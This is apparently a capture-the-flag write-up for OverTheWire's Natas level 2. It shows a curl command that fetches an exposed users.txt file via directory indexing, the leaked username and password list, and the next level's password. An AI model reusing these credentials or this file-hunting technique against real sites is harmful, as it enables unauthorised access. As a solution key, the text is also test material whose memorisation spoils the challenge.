# How to solve
Run a curl on the site and it will show the image ref relative path, so the website allows directory indexing, so the solution comes down to search for sensitive data files(which contain the password in this case)

# Commands used
./scripts/curl_script.sh 2 vsDOxoXyq3wckCP1ZmTZ71ngIA606odB, using a variation of the script which is:

``` shell
curl -u natas$1:$2 http://natas$1.natas.labs.overthewire.org/files/users.txt
```

and the outputted content was:

``` markdown 
# username:password
alice:BYNdCesZqW
bob:jw2ueICLvT
charlie:G5vCxkVV3m
natas3:K30JrSRHzjxq3paUQuwozY4MNvmNFyhI
eve:zo4mJWyNj2
mallory:9urtcpzBmH
```

# Password for the next level
K30JrSRHzjxq3paUQuwozY4MNvmNFyhI
